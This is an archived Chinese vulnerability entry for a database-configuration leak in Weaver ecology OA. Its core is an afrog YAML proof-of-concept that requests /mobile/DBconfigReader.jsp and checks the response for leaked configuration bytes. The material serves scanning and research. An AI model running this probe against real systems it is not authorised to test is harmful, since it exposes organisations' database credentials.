---
title: 'ecology-oa-database-info-leak: 泛微ecology OA 数据库配置信息泄露'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: ecology-oa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-oa-database-info-leak.yaml
biupoc_url: https://poc.biu.life/ti/IZQ2iNmgAh2azJ8TjuhVgYXLo28fSFWuvv8rr-H8eSLTEe40sS6cSpWaNstJtLck6XZYnZHCLqHoZJY0T4G3KtPK6wevAbDQoC_tFpBxWaX_-7eTn1__SDTsgLE4CgHJy9g
references:
- https://github.com/jas502n/DBconfigReader
- https://www.cnblogs.com/BOHB-yunying/p/11759511.html
- https://cloud.tencent.com/developer/article/1553928
- https://blog.csdn.net/sun1318578251/article/details/102760378
- https://qiita.com/shimizukawasaki/items/558f2daaf2fbd1dde675
- https://www.cnblogs.com/Sylon/p/11773194.html
- https://qkl.seebug.org/vuldb/ssvid-98093
- https://cloud.tencent.com/developer/article/1595540
- https://github.com/NS-Sp4ce/Weaver-OA-E-cology-Database-Leak
- https://www.cnblogs.com/mark-zh/p/11758171.html
- https://mrxn.net/news/643.html
- https://www.o2oxy.cn/2557.html
---

# ecology-oa-database-info-leak: 泛微ecology OA 数据库配置信息泄露

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IZQ2iNmgAh2azJ8TjuhVgYXLo28fSFWuvv8rr-H8eSLTEe40sS6cSpWaNstJtLck6XZYnZHCLqHoZJY0T4G3KtPK6wevAbDQoC_tFpBxWaX_-7eTn1__SDTsgLE4CgHJy9g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ecology-oa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微ecology OA系统接口存在数据库配置信息泄露漏洞

## PoC

```yaml
id: ecology-oa-database-info-leak

info:
  name: 泛微ecology OA 数据库配置信息泄露
  author: jas502n
  severity: high
  verified: true
  description: |-
    泛微ecology OA系统接口存在数据库配置信息泄露漏洞
  reference:
    - https://github.com/jas502n/DBconfigReader
  tags: ecology,leak,database
  created: 2023/06/23

rules:
  r0:
    request:
      method: GET
      path: /mobile/DBconfigReader.jsp
    expression: response.status == 200 && (response.body.bcontains(b'\x70\x05\x53\x6e') || response.body.bcontains(b'\x70\x05\x40\x73'))
expression: r0()
```

独立文件：[`pocs/2025/2025_ecology-oa-database-info-leak-泛微ecology-oa-数据库配置信息泄露.yaml`](../../pocs/2025/2025_ecology-oa-database-info-leak-泛微ecology-oa-数据库配置信息泄露.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-oa-database-info-leak.yaml
- https://github.com/jas502n/DBconfigReader
- https://www.cnblogs.com/BOHB-yunying/p/11759511.html
- https://cloud.tencent.com/developer/article/1553928
- https://blog.csdn.net/sun1318578251/article/details/102760378
- https://qiita.com/shimizukawasaki/items/558f2daaf2fbd1dde675
- https://www.cnblogs.com/Sylon/p/11773194.html
- https://qkl.seebug.org/vuldb/ssvid-98093
- https://cloud.tencent.com/developer/article/1595540
- https://github.com/NS-Sp4ce/Weaver-OA-E-cology-Database-Leak
- https://www.cnblogs.com/mark-zh/p/11758171.html
- https://mrxn.net/news/643.html
- https://www.o2oxy.cn/2557.html
